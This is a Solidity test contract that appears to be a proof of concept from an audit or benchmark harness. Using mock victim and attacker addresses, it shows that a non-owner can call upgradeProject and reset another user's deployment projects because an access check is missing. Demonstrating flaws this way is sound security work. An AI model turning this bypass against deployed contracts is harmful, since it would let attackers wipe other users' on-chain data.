// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        bytes32 p3 = keccak256("project-3");

        _createDeploymentProject(victim, p1);
        _createDeploymentProject(victim, p2);
        _createDeploymentProject(victim, p3);

        // Owner call succeeds and resets the project.
        blueprint.upgradeProject(p1);
        _assertReset(p1);

        // Non-owner call through the harness bypass helper also succeeds.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", p2);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        _assertReset(p2);

        // Direct non-owner call succeeds identically.
        vm.prank(attacker);
        blueprint.upgradeProject(p3);
        _assertReset(p3);
    }

    function _createDeploymentProject(address user, bytes32 pid) private {
        vm.prank(user);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 1, "project not populated");
    }

    function _assertReset(bytes32 pid) private view {
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(pid);
        assertEq(ids.length, 0, "project not reset");
    }
}
